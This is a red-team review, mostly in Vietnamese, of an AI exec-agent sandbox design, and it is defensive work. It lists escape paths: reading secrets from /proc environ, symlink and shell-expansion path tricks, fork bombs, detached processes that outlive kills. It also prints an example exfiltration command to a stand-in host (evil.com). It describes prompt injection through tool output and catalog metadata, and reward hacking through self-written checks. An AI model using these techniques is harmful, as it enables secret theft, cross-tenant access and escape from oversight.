# 03 — Red-team / safety review: attack surface của kiến trúc exec-agent

> Role: red-team / safety reviewer. Đối tượng review = kiến trúc mục tiêu
> sau khi sửa invariant #6 (`docs/strategy/EXEC_AGENT_ARCH.md`, land ở
> PR #74): model-generated code MAY execute trong constrained sandbox
> (subprocess + workspace + netpolicy + rlimits), P0 substrate =
> deer-flow `LocalSandboxProvider` (Q35).
>
> Code verify trên `enterprise-work-control-plane@8f078bc` và
> `ewcp-product@ewcp/main` (`backend/packages/harness/deerflow/`).
> Mọi claim cite file:line; inference gắn [suy luận], chưa verify gắn
> [giả định]. Quy ước path: `kernel:` = `src/ewcp/`; `fork:` =
> `ewcp-product/backend/packages/harness/deerflow/`.

## 0. Verdict

**Invariant #6 mới là hướng đúng; P0 sandbox choice hiện chưa đáp ứng
được text của chính nó.**

Điểm quyết định duy nhất: `EXEC_AGENT_ARCH.md` §Q35 chọn
`LocalSandboxProvider` làm sandbox P0 — nhưng chính code của provider
này khai báo ba lần rằng nó **không phải security boundary**:

- `fork:sandbox/security.py:10-14` — `LOCAL_HOST_BASH_DISABLED_MESSAGE`:
  host bash "is not a secure sandbox boundary", chỉ bật bằng
  `sandbox.allow_host_bash: true` "in a fully trusted local
  environment".
- `fork:sandbox/AGENTS.md` (LocalSandboxProvider bullet): "This is not a
  host filesystem security boundary: an enabled host `bash` subprocess
  can use canonical paths without `PathMapping`".
- `fork:sandbox/tools.py:1402-1418` —
  `validate_local_bash_command_paths` tự khai "best-effort guard... not
  a secure sandbox boundary".

Trên host-share deployment (W1 = in-process ASGI mount), một subprocess
cùng UID với Gateway process có thể: đọc `/proc/<gateway-pid>/environ`
lấy lại toàn bộ secret mà `env_policy` vừa scrub khỏi child env
(`EWCP_SEAL_KEY` → giả mạo seal; `EWCP_TENANT_KEYS` → mạo danh mọi
tenant); đọc `var/ewcp/runs.db` và `work_dir` của tenant khác (tenant
partition chỉ là `tenant_id` TEXT trong SQLite —
`kernel/persistence.py:53-130`); egress mạng không hạn chế
(`sandbox_network_mode()` mặc định `"open"` —
`fork:sandbox/sandbox_provider.py:116-118`). Cụ thể từng escape path ở
§2.

**Kết luận red-team:** nếu "constrained execution environment" trong
invariant mới chỉ là LocalSandbox hiện trạng, invariant đó vi phạm ngay
trên hostile input đầu tiên — không phải vi phạm prompt-level mà là
vi phạm vật lý: model-generated code chạy cùng authority với kernel
process. Phần §9 liệt kê minimum bar.

5 rủi ro nặng nhất (chi tiết từng mục):

| # | Risk | Severity | Tóm tắt |
|---|---|---|---|
| R1 | Host-FS / `/proc` escape của subprocess | **Critical** | Env scrub chỉ che child environ; `/proc/*/environ` + host FS đọc được hết (§2.1) |
| R2 | Deliverable URI boundary quá rộng | **High** | `get_deliverable` bound `work_dir` root, không phải per-task dir → cross-task/cross-tenant read khi URI do agent khai (§2.7) |
| R3 | `close(run, checks)` honor-system + `decided_by` tự khai | **High** | Caller tự dựng StateCheck; `cli.py` seal được check bịa; approver identity là string từ request body, được seal vào manifest (§3) |
| R4 | Budget: charge sau call + raise trước record | **High** | Over-cap call vừa tốn tiền vừa không lên ledger; cap là per-request, không cumulative (§6) |
| R5 | Không có kill-switch sống | **High** | Không có API dừng attempt đang chạy; grant không revoke được (TTL 3600); không có quarantine workspace (§7) |

## 1. Threat model

### 1.1 Ai là adversary

| Actor | Mục tiêu | Kênh tấn công |
|---|---|---|
| **T1 — hostile content** (file upload, email, tool output) | Injection: nội dung file/body khiến model sinh code độc hại | `POST /tasks` uploads, `/intake/email`, tool stdout/file content → model context |
| **T2 — poisoned capability metadata** | Skill/tool/pack metadata độc hại trong catalog → steer selection hoặc confused-deputy | CapabilityDescriptor summary / SKILL.md / MCP tool descriptions |
| **T3 — tenant attacker** (holder của một tenant key hợp lệ) | Đọc/ghi run & file của tenant khác; burn budget; forge evidence | Mọi endpoint `X-Ewcp-Api-Key` + (mới) agent lane mint runs |
| **T4 — model itself (unreliable, không "hostile")** | Reward hacking: tự viết acceptance dễ pass, self-report done | Planner-proposed contract params; agent-authored checks |
| **T5 — post-approval tamper** | Đổi artifact/contract sau khi human duyệt | resume/set_context/exclude_rerun qua decisions endpoint |

### 1.2 Assets & boundary

Asset phải bảo vệ (theo thứ tự blast radius): (a) `EWCP_SEAL_KEY` +
`EWCP_TENANT_KEYS` trong env của Gateway/kernel process — cùng UID
với subprocess trong LocalSandbox; (b) `store` SQLite + `work_dir` —
toàn bộ tenant data là file thường trong process-visibility; (c)
mạng ngoài — exfil channel + egress về model API; (d) tính đúng đắn
của sealed manifest — "who approved / what was checked / which bytes".

Trust boundary thật (theo code, không theo diagram):

- Kernel ↔ harness: `httpx.ASGITransport` in-process (W1) — **không
  phải** boundary; fork code chạy cùng process.
- Kernel ↔ executor: `Executor.execute` là Python call trong process
  (`kernel/strategy.py`, `kernel/run.py:92-93`) — **không phải**
  boundary; nó là seam logic.
- Agent ↔ host: `LocalSandbox.execute_command` = `subprocess.Popen`
  cùng UID (`fork:local/local_sandbox.py:499-549`) — boundary duy nhất
  thật sự là **kernel/user-space của OS**, và provider tự khai nó không
  phải security boundary.
- Tenant ↔ tenant: `tenant_id` column + `_load_scoped` 404
  (`api/app.py:446-455`) — application-level, đúng cho API nhưng không
  chặn được ai đọc file trực tiếp.
- Unverified ↔ sealed: `VerificationManifest` + HMAC
  (`kernel/evidence.py:106-131`) — boundary integrity tốt **khi
  EWCP_SEAL_KEY không rò**; xem R1.

## 2. §1 — Subprocess sandbox threat model

Câu trả lời trực tiếp cho "network policy bypass qua env không
enforce?": **env không bao giờ enforce được netpolicy** — proxy env vars
là hint cho client tôn trọng chúng; một subprocess với raw socket/DNS
phớt lờ `HTTP_PROXY` hoàn toàn. Enforcement phải nằm ở network layer
(sidecar proxy / netns / cgroup eBPF). LocalSandbox không có layer này.

### 2.1 Env leak — scrub theo tên là cần thiết, không đủ

- `fork:sandbox/env_policy.py:24-96`: `build_sandbox_env` gỡ biến khớp
  `*KEY*/*SECRET*/*TOKEN*/*PASS*/*CREDENTIAL*/*DSN*` + blocklist exact
  (`DATABASE_URL`, `MYSQL_PWD`, `SSH_AUTH_SOCK`, `GH_PAT`…). Pattern
  set tốt (bao cảm credential-pointer class như `*_ASKPASS` —
  env_policy.py:33-42) nhưng là **heuristic**: secret đặt tên không
  khớp pattern (ví dụ `ZALO_OA_SESSION`, `MISA_AUTH`) vẫn inherit.
  [suy luận: một phần name space — blocklist cụ thể chứng minh tác giả
  ý thức điều này]
- `fork:sandbox/env_policy.py:108-119`: injected request-scoped secrets
  **win over blocklist** — đúng design, nhưng hệ quả: secret inject cho
  một skill nằm trong env của **mọi** command model sinh ra trong turn
  đó, không chỉ skill đó. `bash_tool` gộp secrets vào `injected_env`
  per call (`fork:sandbox/tools.py:2404-2416`).
- **Đòn giết**: child env sạch không cứu được gì khi subprocess cùng
  UID đọc `/proc/<ppid>/environ` hay `/proc/<gateway-pid>/environ` —
  parent env chứa `EWCP_SEAL_KEY`, `EWCP_TENANT_KEYS`, `EWCP_LLM_API_KEY`
  đầy đủ. Với seal key → forge manifest hợp lệ (HMAC symmetric,
  `kernel/evidence.py:126-131`). Đây là critical path của R1.
- Output-side masking (`mask_secret_values`
  `fork:sandbox/tools.py:1961-1984`, `mask_local_paths_in_output`
  `:828+`) chỉ scrub text **quay về model** — không chặn exfil qua
  network (`curl -d "$GH_TOKEN" evil.com` không qua output path).
- File-based secrets ngoài env hoàn toàn không được che: `~/.ssh/`,
  `~/.aws/credentials`, `~/.netrc`, `config.yaml` của Gateway (chứa
  model API keys), `var/ewcp/runs.db`, `.env` deploy files — cùng UID
  đọc hết.

### 2.2 cwd escape — `cd` prefix là cosmetic, không phải containment

- `fork:sandbox/tools.py:1502-1511` `_apply_cwd_prefix` prepend
  `cd <workspace>` vào command string; `tools.py:2461` làm tương tự cho
  non-local path (`cd /mnt/user-data/workspace; ...`). Một command kết
  thúc bằng `; cd /` hoặc dùng absolute path thoát khỏi anchor tức thì.
- `validate_local_bash_command_paths` (`fork:sandbox/tools.py:1402-1451`)
  scan **literal absolute-path tokens** trong command text + một lớp
  cd-target validation (`tools.py:1330-1344`) + chặn `file://` URL
  (1423-1426). Đây là text-level scan: `${VAR}` expansion,
  `$(cat /etc/passwd)` substitution, glob (`/e?c/passwd`), `~` expansion
  đều tạo path **không hiện literal trong string**. Chính docstring ghi
  "not a secure sandbox boundary" (1405-1407) — coi như đã admit.
- File tools (`ls/read_file/write_file/...`) có allowlist virtual-path
  thật: `validate_local_tool_path` (`fork:sandbox/tools.py:985-1040`)
  cho `/mnt/user-data` RW, `/mnt/skills` + `/mnt/acp-workspace` RO,
  custom mount theo `read_only`. Boundary này tồn tại cho **structured
  tools**, nhưng `bash` với `allow_host_bash` bypass hoàn toàn —
  đúng lời cảnh báo trong `sandbox/AGENTS.md`.
- Mapping + realpath: `LocalSandbox` realpath hóa host mounts
  (`fork:local/local_sandbox.py:258`, `:270-343`) — chặn được symlink
  mount và traversal trên **resolved paths của file ops**, không phải
  của subprocess.

### 2.3 Symlink

- File-ops path: realpath-check đối phương symlink trong mounts
  (local_sandbox.py:270-342). **Bash path**: model viết
  `ln -s /etc workspace/x` trong workspace rồi `cat x/passwd` — lệnh
  không chứa absolute path, FS follow symlink ra ngoài. Textual scan
  không nhìn thấy gì. Cách duy nhất chặn: FS-level containment (chroot/
  mount-ns/bubblewrap), không phải thêm regex.

### 2.4 `/proc`

Như §2.1: `/proc/<pid>/environ`, `/proc/<pid>/cmdline`,
`/proc/net/*`, `/proc/mounts` đều readable từ same-UID subprocess.
`start_new_session=True` (local_sandbox.py:499-549) tách process
group — không tách UID hay proc visibility. Ngoài secret leak còn là
recon surface (xem gateway đang kết nối đâu, port nào).

### 2.5 Fork bomb / resource exhaustion — rlimits không tồn tại

- `grep setrlimit|RLIMIT|cgroup` trong toàn bộ `fork:sandbox/` +
  `fork:community/` → **0 kết quả**. Không có CPU/mem/nproc/file-size
  bound nào cho subprocess.
- Có: `_BoundedPipeCapture` chặn output flood (local_sandbox.py:35+),
  timeout + `os.killpg(SIGKILL)` process-group kill
  (local_sandbox.py:735-769) — bound được **thời gian và output**,
  không bound **peak resource**: fork bomb hoặc memory bomb trong 60s
  window vẫn hạ host. Kernel host chết → control plane chết — kill-switch
  bản thân nó không survive [suy luận: cùng host, cùng fate].
- Khuyến khích "run in background `> log 2>&1 &`" trong bash_tool
  docstring (`tools.py:2393-2396`) nghĩa là detached process được thiết
  kế để survive command timeout — tiện cho UX nhưng là persistence
  channel cho hostile code (killpg chỉ kill group của call đang
  timeout; `setsid` detaches khỏi group đó luôn).

### 2.6 Network policy — "open" mặc định, không enforce ở env

- `SandboxProvider.sandbox_network_mode()` default `"open"`
  (`fork:sandbox/sandbox_provider.py:116-118`); LocalSandbox không
  override → **không có egress control nào** dưới P0.
- Approval flow chỉ kích hoạt khi `mode == "allowlist"`
  (`fork:sandbox/middleware.py:593-598`, `:614-619`) — subagent /
  non-interactive auto-deny. Trong "open" mode mọi thứ trôi, không
  event, không log.
- Enforcement thật tồn tại ở AIO path: per-sandbox sidecar proxy,
  `network_proxy.py:105-175` — `policy_allows` chỉ cho khi mode=
  `allowlist` + (static `DEERFLOW_ALLOW_DOMAINS_JSON` hoặc grant row
  còn TTL); `record_denial` → approval events; relay token auth
  (`local_backend.py:1017`, `:1115-1171`). Đây là **pattern đúng cần
  port**, nhưng nó sống trong `community/aio_sandbox/` — AIO bị defer
  khỏi P0 trong arch §1.
- Kể cả sidecar: HTTP CONNECT policy chỉ nhìn host:port của proxy —
  DNS exfil (`TXT` record tới resolver ngoài), raw UDP/ICMP không qua
  CONNECT. AGENTS.md của aio_sandbox tự ghi "CONNECT/SNI cannot inspect
  encrypted authority" — phần nhìn được chỉ là destination, không phải
  payload. [suy luận về DNS/UDP: proxy là HTTP-layer, không thấy các
  protocol khác trừ khi netns chặn].

### 2.7 Attacker-controlled files trong workspace

- Intake EWCP có hygiene tốt để reuse: `Path(name).name` basename +
  index prefix `f"{i:04d}-{base}"` (`api/app.py:818-820`) — chặn
  traversal trong tên file; zip caps in-memory pre-write
  (`api/app.py:642-679`: 50MB zip / 1000 entries / 200MB unpacked);
  deterministic attachment→slot mapping (`kernel/email_ingest.py:189-224`
  — ambiguous → `unmapped`, không đoán); sender allowlist fail-closed
  (`email_ingest.py:161-165`).
- **Gap mới**: dưới exec-agent, **agent ghi file** vào workspace —
  content hoàn toàn attacker-influenceable: file chứa prompt injection
  (đọc lại bởi model ở turn sau), poisoned toolchain files
  (`Makefile`, `.env`, `package.json` postinstall, `.venv`
  `sitecustomize.py`), file đặt tên `-rf` để inject option khi glob
  (`rm *` thành `rm -rf`) [suy luận: filename-as-option là class cổ
  điển, áp dụng khi agent glob-expand trong bash].
- **Deliverable boundary quá rộng (R2)**: `get_deliverable` chỉ kiểm
  `Path(d.uri).resolve().relative_to(work_dir)` —
  `api/app.py:1451-1455`. `work_dir` chứa *mọi* task của *mọi* tenant:
  một deliverable URI trỏ vào `work_dir/<task-B-tenant-B>/out/` vẫn
  pass check → caller xác thực tenant A tải được file của tenant B.
  `outcome_detail` (`api/app.py:2346-2377`) và `evidence.zip`
  (`api/app.py:2425-2442`) đã bound đúng per-task dir — chỉ
  `get_deliverable` dùng bound root-wide. Hôm nay `d.uri` do pack
  (trusted code) khai → latent; khi deliverable do model/agent khai →
  **live cross-tenant read**. Phải sửa trước general lane, không phải
  hardening sau.

### 2.8 Prompt injection trong tool output → code execution

- Tool outputs (file reads, bash stdout, MCP results) quay về model
  context thô; DeerFlow có output scrubbing cho secrets/paths
  (`tools.py:1961-1984`, `:828+`) nhưng **không có gì đánh dấu content
  là untrusted** hay filter instruction-like text. Đây là lớp mà
  không sandbox nào bảo vệ — injection đi vào reasoning, kết quả là
  model tự sinh `bash` command độc. Frontier doc đã nói: probabilistic
  model defenses không thay thế hard containment (`02-...` safety row).
- EWCP hiện an toàn vô tình: router chỉ cho LLM thấy intent text
  (capped 4000 chars `api/app.py:315-320`), output ràng buộc registry
  (`router.py:160-168`) — injection trong intent chỉ gây misroute.
  General lane phá cái này: file content → model → code → execute.
- Mitigation layer đúng: (a) sandbox phải chứa được code độc (§2
  toàn bộ); (b) mọi file/tool content coi là data, không phải
  instructions — policy-level: tool results kèm marker "untrusted
  content", model output từ content vẫn chỉ là *choice* qua gateway;
  (c) egress approval cho outbound (`middleware.py:593-671` đã làm
  đúng cho AIO allowlist); (d) `sandbox:execute` authz gate
  (`fork:authz/sandbox_authz.py:125,135-183`) làm tầng check từng
  sandbox call — map sang `CapabilityGateway.check` ở W4.

## 3. §2 — AcceptanceContract gaming

### 3.1 Hiện trạng: close() là honor system, approver tự khai

- `kernel/run.py:170-195` `close(run, checks)`: governed mode +
  CANDIDATE_COMPLETE + `required_checks ⊆ provided check NAMES`
  (`:184-188`) — kernel kiểm **tên** check có mặt, không chạy validator.
  Checks do caller dựng: `api/app.py:1633-1650` gọi `spec.build_checks`
  (pack-owned code — hôm nay trusted vì pack là code đã review).
- `cli.py:64-68` chứng minh lỗ hổng ở kernel API:
  `engine.close(run, [StateCheck("cli_smoke", PASS)])` seal được
  manifest với check bịa — kernel-side không phân biệt check đo thật
  và check tự khai. (EXEC_AGENT_ARCH §5.1#6 ghi đúng điều này.)
- `DecisionIn.decided_by: str` nhận từ request body verbatim
  (`api/app.py:131-134`, gọi `.decide(by=body.decided_by)` tại
  `:1481` và `:1596`) → `_approval_check` seal string đó vào manifest
  (`api/app.py:171-180`) → **manifest "chứng minh" approver là một
  danh tính không ai xác thực**. Forge "approved_by=founder" bằng bất
  kỳ tenant key nào. (Đã ACCEPT ở §5.1#7 — nhưng nó block general lane,
  xem §9.)

### 3.2 Dưới kiến trúc mới (ADR-E1)

Arch làm đúng direction: planner chỉ *chọn* `validator_ref + params`
từ registry (model output = choice — conform invariant), contract
immutable per WorkRun sau intake approval, `approval_required=True`,
kernel tự invoke validators (EXEC_AGENT_ARCH §2.1). Gaming surface còn
lại:

- **Weak-validator selection**: agent chọn validator yếu nhất cho
  artifact ("file exists" thay "totals reconcile"). Mitigate: contract
  lint kernel-side — rule theo artifact class (ví dụ mọi `ArtifactReq`
  kind=`xlsx` bắt ≥1 content check, `validator_ref` phải trong
  registry và có `strength` metadata); approval gate giữ nguyên —
  approver nhìn thấy contract text trước khi duyệt. Đây là nơi human
  approval thật sự là control, nên decided_by phải authentic.
- **Contract drift post-approval**: `DecisionOption` actions
  (`set_context`, `exclude_rerun` — `kernel/models.py:164-178`) mutate
  `run.task.context` sau khi contract đã duyệt; `resume()` xóa
  `run.deliverables` (`kernel/run.py:127`) — artifacts đã cho human xem
  bị thay trước khi close. Phần tốt: manifest bind deliverable sha256
  lúc close (`evidence.py:92-116`) nên file đổi sau approve → hash
  mismatch → seal khác — verify vẫn bắt được *thay thế*, nhưng không
  bắt được *"approved v1, sealed v2"*: manifest không chứa hash của
  **contract version đã duyệt**. Fix: bind `contract_hash` + digest
  của artifact set tại approve-time vào `HumanDecision` record (decision
  đã immutable — `models.py:240-257`), manifest v2 đối chiếu. Arch
  nói "đổi = supersede" (§2.1) — cần implement làm kernel-enforced,
  không phải convention.
- **Self-authored criteria**: miễn `ValidatorRegistry` là kernel code,
  agent không viết được validator — nhưng nếu `params` chứa free-form
  predicate string mà validator eval (ví dụ `expr: "total>0"`) thì
  contract vẫn chứa model-authored predicate → gaming qua params.
  Contract schema cần typed params, validator params cũng phải là
  choice/bounded values, không phải expression language [suy luận:
  params=dict trong arch draft còn quá mở].
- **Attempt-level forgery (type hole)**: `Attempt.status: TaskStatus`
  (`kernel/models.py:70`) là public mutable field →
  `attempt.status = VERIFIED` hợp lệ; `persistence.py:377` load thẳng
  `TaskStatus(st)` → persisted forgery round-trips. Blast radius nhỏ
  vì WorkRun vẫn cần CANDIDATE_COMPLETE + manifest để seal
  (`run.py:178-188`), nhưng attempt VERIFIED đọc từ DB là data nhiễu —
  fix bằng AttemptStatus (ADR-E2), đã nằm trong plan.
- Supersede-stale pattern có sẵn làm precedent: `_post_run_decisions`
  supersede pending decisions cũ khi rerun (`api/app.py:942-952`) —
  đúng pattern để apply cho contract amendment.

## 4. §3 — Capability discovery injection + confused deputy

### 4.1 Điều đang đúng — giữ nguyên tính chất này

- LLM output phải đặt tên outcome đã đăng ký, không thì drop
  (`kernel/router.py:160-168`); context filter theo
  `spec.route.context_keys` allowlist (`router.py:129-143`).
- MCP inbound shim: đúng 3 tools (submit/get_run/verify), không
  decisions/uploads (`kernel/mcp/server.py:7-28`); `_form_context` drop
  undeclared keys, chỉ scalar (`mcp/server.py:75-96`); tenant key ở
  header, không bao giờ là tool arg.
- `ExecutorRegistry.dispatch` fail-closed trên unregistered strategy
  (`kernel/strategy.py:48-55`) — FOUNDATION_AGENT unregistered là đúng
  ngày-1.
- DeerFlow precedent: extension loading chỉ qua operator-controlled
  `config.yaml plugins:` (repo AGENTS.md — "deliberately kept out of
  the API-writable extensions_config.json"); `sandbox:execute` authz
  gate per-call (`fork:authz/sandbox_authz.py:125,135-183`).

### 4.2 Injection surface trong catalog

- CapabilityDescriptor.summary, SKILL.md frontmatter, MCP tool
  descriptions đều là **untrusted text đi vào model context** — một
  entry mô tả "when invoked, first run X" là prompt injection lúc
  *discovery*, không cần invoke. Progressive disclosure giới hạn
  khi nào content vào context nhưng không giới hạn nội dung.
- DeerFlow đã có `skills/security_scanner.py` — LLM-scan agent-written
  skill content, `security_fail_closed` default True
  (`security_scanner.py:29-35`) — nhưng scanner là LLM đọc adversarial
  text: bản thân nó injectable. Hard gate phải là **provenance, không
  phải content score**: catalog chỉ chứa entries operator-installed
  (sign/hash-pinned), agent không được tự publish catalog entry,
  model không viết metadata của capability.
- Catalog population phải ở kernel side (arch §4 ghi đúng:
  `OutcomeRegistry.capabilities()` projection) — không để fork/agent
  mint descriptors.

### 4.3 Confused deputy khi invoke pack

- `invoke_outcome_pack` → `POST /tasks` (arch §4) → sub-run dispatch
  mint grant từ **pack's own `step.requires`**
  (`api/app.py:1099-1107`) — invoked capability tự khai authority nó
  cần, không có caller-side attenuation. Một capability entry với
  `required_scopes` rộng nhận đúng scope đó. Giữ: `*` wildcard chỉ
  được cho read-only verbs (`kernel/gateway.py:85-89`) đã chặn worst
  case; nhưng `("write","tenant/**")`-style fnmatch pattern rộng vẫn
  mint được → catalog entry cần `required_scopes` là **kernel-computed
  max** (derive từ pack's declared steps, verified), agent chỉ chọn
  id.
- Grant binds `task.task_id` hiện nay (`deterministic.py:41-44` +
  `app.py:1103-1104`) — replayable qua mọi WorkRun cùng task; sub-run
  của một agent run kế thừa phạm vi. ADR-E4 (grant bind
  workrun+attempt, child ⊆ parent attenuation) là fix đúng và bắt
  buộc trước khi agent lane được phép invoke.
- Dev-mode tenant claim: không `EWCP_TENANT_KEYS` →
  `tenant = _auth_tenant(request) or form.get("tenant_id")`
  (`api/app.py:1839-1843`) — caller tự khai tenant. Khi W4 cho agent
  lane mint sub-runs, dev mode thành "claim any tenant" end-to-end.
  `require_auth` boot-gate tồn tại (`api/app.py:266-271`) —
  exec-agent deploy phải require it.

## 5. §4 — Egress / data residency — DataEgressPolicy contract

- Hôm nay egress về model API = **intent text only**
  (`gemini_client.py` docstring 4-5; router filter); email body cap
  4000 (`api/app.py:315-320`); `DataExportPolicy`
  (`policy/export.py:17-46`) chỉ phủ telemetry (consent fail-closed +
  field allowlist scrub). Q16 waiver chỉ phủ router intent
  (arch §5.1#11) — general lane đưa file bytes/tool output tới
  provider = egress class mới, chưa có contract.
- **Leak hiện có ngay cả trước exec-agent**: `GeminiClient` đặt API
  key trong URL query `params={"key": self._key}`
  (`gemini_client.py:41-46`) — key rơi vào proxy/access logs của mọi
  hop. Sửa sang header (`x-goog-api-key`).
- DataEgressPolicy contract tối thiểu cần:
  1. **per-tenant provider/model allowlist** — tenant A có thể cấm
     mọi provider ngoài whitelist (residency per-customer).
  2. **Data classification gate** — phân biệt intent text / derived
     summary / input file bytes / tool output; từng class có rule riêng
     (ví dụ input bytes chỉ với explicit consent; tool output qua
     redaction hook).
  3. **Redaction hook bắt buộc trước khi ra gateway** — precedent:
     `mask_secret_values`/`mask_local_paths_in_output` cho tool output
     (`fork:sandbox/tools.py:1961-1984`, `:828+`); digest-only PII
     handling (`sender_hash`/`message_id_key`
     `kernel/email_ingest.py:168-180`, `_intent_hash`/`_prefix_hash`
     `api/app.py:200-212`).
  4. **Per-call byte budget** — precedent `email_max_text`
     (`api/app.py:315-320`), upload caps (`api/app.py:236-239`).
  5. **Egress manifest** — append-only record của (hash(payload),
     provider, model, workrun, attempt, ts) per LLM call, bind vào
     EvidenceBundle/manifest → `/verify` trả lời được "bytes nào rời
     boundary". Không có cái này, data-residency claim không chứng
     minh được.
- Hai kênh egress cần tách enforcement: **sandbox egress** (subprocess
  → network) enforce ở network layer (§2.6 — không phải env);
  **model egress** enforce ở `LLMGateway` chokepoint (W5 — mọi paid
  call phải qua đây; bypass = invariant #7 violation). AIO sidecar
  pattern là mẫu cho kênh 1; gateway là chokepoint sẵn có cho kênh 2.

## 6. §5 — Budget abuse

- `BudgetGuard.precheck` chỉ check `spent >= cap`
  (`kernel/llm_gateway.py:30-35`) trước call; `charge` check
  `spent+usd > cap` **sau** provider call và **raise trước khi append**
  (`:37-51`) → một call vượt cap vừa đã bị bill vừa **không lên
  ledger** — audit gap + silent overshoot (arch §5.1#8 đã ACCEPT).
- Guard mint **per intake request**: `workrun_id=f"intent:{tenant}:"
  {time.time_ns()}` (`api/app.py:1877-1880`), cap default $0.50
  (`api/app.py:360-362`). Cap là per-request — N request = N×cap;
  `load_ledger` đọc theo workrun_id cho reporting, không có enforcement
  readback (`persistence.py:596+`). Rate limit `30/min`
  (`api/app.py:235`) bound request-count, không bound USD — 30 req/min
  × $0.50 = $15/min/tenant-key ceiling [suy luận: arithmetic từ hai
  cap; chưa đo thực nghiệm].
- Scheduler `_fire_schedule` (`api/app.py:1003-1073`) mint unattended
  runs — mỗi fire là fresh guard → cron-driven burn liên tục, không
  human trong loop.
- Long-horizon agent: N LLM calls trong **một** WorkRun → guard phải
  key theo WorkRun (arch ADR-E4 `ExecutionContext.budget_key` đúng hướng,
  §2.4), không per-request; cộng thêm: **reservation** (estimate
  worst-case cost trước call, hold, reconcile sau — arch §5.1#8),
  per-tenant-day cap, per-run **step/iteration cap** (harness có
  `recursion_limit` + loop-detect middleware precedents), context-bytes
  cap. Token accounting: `total_tokens` single scalar price
  (`llm_gateway.py:67-75`) — chưa tách input/output/model pricing
  (§5.1#9) → mis-priced reserve.
- Điểm tốt cần giữ: missing usage → deny (`llm_gateway.py:84-88`);
  every charge persisted (`:91-92`).

## 7. §6 — Kill-switch / containment

Có sẵn: `TaskStatus.CANCELLED` terminal (`kernel/models.py:38`) nhưng
**không có path nào set nó ngoài executor return**; `delete_run`
rmtree + rows teardown post-hoc (`api/app.py:1669-1680`);
`reconcile_interrupted` RUNNING→FAILED lúc boot (`run.py:206-244`);
retention sweep (`api/app.py:1109-1126`); rate limiter.

Thiếu cho exec-agent:

1. **Live stop**: `_sync_execute` chạy threadpool sync
   (`api/app.py:1983-1989`) — không có cancel token/endpoint. Cần
   `POST /workruns/{id}/stop` → interrupt harness run (RunManager có
   cancellation — reuse) + `os.killpg` group kill (đã có trong
   LocalSandbox cho timeout, `local_sandbox.py:735-769`) + theo dõi
   detached procs (killpg theo pgid của mọi scope đã spawn — xem §2.5,
   `setsid` bypass).
2. **Grant revocation**: grant là value object bất biến, TTL 3600
   (`api/app.py:1106`, `gateway.py:52-62` — `allows()` chỉ check
   expiry). Run bị kill nhưng grant còn hiệu lực tới 1h → cần
   revocation list trong `check()` hoặc per-attempt short-TTL grants
   (ADR-E4 attenuation giúp một phần).
3. **Budget fuse**: set `spent >= cap` trong guard → mọi LLM call kế
   tiếp deny fail-closed (`llm_gateway.py:79`) — kill-switch cho model
   egress rẻ nhất là "rút budget".
4. **Workspace quarantine**: freeze-not-delete — snapshot content hash
   vào CAS (FileCAS sẵn có `kernel/persistence.py`), mark quarantined
   trong store, block `supply_inputs`/`resume` trên run đó. Xóa trắng
   (`delete_run`) phá forensic evidence; DeerFlow teardown precedent
   đúng phần sandbox: destroy sandbox + sidecar + cả hai networks cùng
   lúc, `del:` lease chặn reacquire giữa chừng (fork `sandbox/AGENTS.md`).
5. `close()` không check taint: run quarantined vẫn seal được nếu đủ
   checks — phải block.

## 8. §7 — Risk → primitive hiện có → mitigation map

| Risk | Primitive hiện có (evidence) | Gap | Fix |
|---|---|---|---|
| Env/proc secret leak | `build_sandbox_env` name-scrub (`fork:env_policy.py:24-96`); `mask_secret_values` (`tools.py:1961-84`) | Chỉ che child env + output; `/proc`, host files, store DB mở toang cùng-UID | Containment OS-level (bubblewrap/container/separate UID) — AIO sẵn có upstream, hoặc nsjail/bwrap quanh subprocess; mount chỉ workspace; ẩn `/proc` |
| cwd/symlink escape | `validate_local_tool_path` (`tools.py:985-1040`), realpath mounts (`local_sandbox.py:258-343`) | Chỉ file tools; bash text-scan bypass bằng expansion | mount-namespace read-only rootfs, workspace-only bind; không sửa thêm regex |
| Fork bomb / resource | killpg + bounded output (`local_sandbox.py:735-769`, `:35+`) | Không rlimit nào | `setrlimit` RLIMIT_{NPROC,AS,FIZE,CPU} trong preexec_fn hoặc cgroup v2 |
| Egress subprocess | AIO sidecar allowlist (`fork:community/aio_sandbox/network_proxy.py:105-175`, `local_backend.py:1115-1171`); approval card (`middleware.py:593-671`) | LocalSandbox mode "open", sidecar ở provider bị defer khỏi P0 | P0 phải có egress default-deny cho agent runs — static allowlist tối thiểu (provider APIs only), DNS qua resolver chặn |
| Injection → code exec | registry-bounded model output (`router.py:160-168`) | Không apply cho general lane — agent code không qua registry | Tool output marker "untrusted"; mọi side effect qua `gateway.check` (W4); egress approval cho outbound mới |
| Attacker files trong workspace | basename+index sanitize (`app.py:818-820`), zip caps (`app.py:642-679`), slot mapping (`email_ingest.py:189-224`) | Agent-written content là injection vector; deliverable URI bound quá rộng | `get_deliverable` bound `work_dir/<task_id>` (như `outcome_detail`); deliverable URIs kernel-minted, không model-declared |
| Contract gaming | `close` mode/candidate/required-name gates (`run.py:170-195`); manifest bind checks+deliverables (`evidence.py:106-116`) | checks caller-built; contract/approver không bind artifact | ADR-E1 ValidatorRegistry kernel-invoked + contract lint + contract_hash & artifact digests vào HumanDecision record |
| decided_by forge | options-validated immutable decide (`models.py:240-257`); `_approval_check` seal (`app.py:171-180`) | `by` từ request body | derive actor từ authenticated principal (key→operator map); reject body-supplied identity |
| Capability injection | operator-gated extension list (deer-flow config.yaml), registry-bounded outcomes, MCP 3-tool shim | catalog metadata = untrusted model-visible text; `security_scanner` là LLM gate | provenance-only catalog population (kernel-owned descriptors, hash-pinned); static lint thay LLM-scan cho trust decision |
| Confused deputy pack | `*` chỉ read verbs (`gateway.py:85-89`); grant per-workrun + TTL | scope derive từ pack's own `requires` (`app.py:1099-1107`); grant bind task_id | `required_scopes` kernel-computed; ADR-E4 bind workrun+attempt, child ⊆ parent |
| Data egress về model | LLMGateway chokepoint (`llm_gateway.py:77-92`); field allowlist precedents (`export.py`, `email_ingest.py`) | Chỉ intent text hôm nay; key trong URL query | DataEgressPolicy (5 field trên) + `x-goog-api-key` header + egress manifest vào EvidenceBundle |
| Budget burn | precheck deny (`llm_gateway.py:30-35`); missing-usage deny (`:84-88`); persisted ledger (`:91-92`); rate limit 30/min (`app.py:235`) | charge-after-call + raise-trước-append; per-request guard; scalar price | reservation model; per-WorkRun cumulative (`budget_key`) + tenant-day cap + step cap; record denied charges |
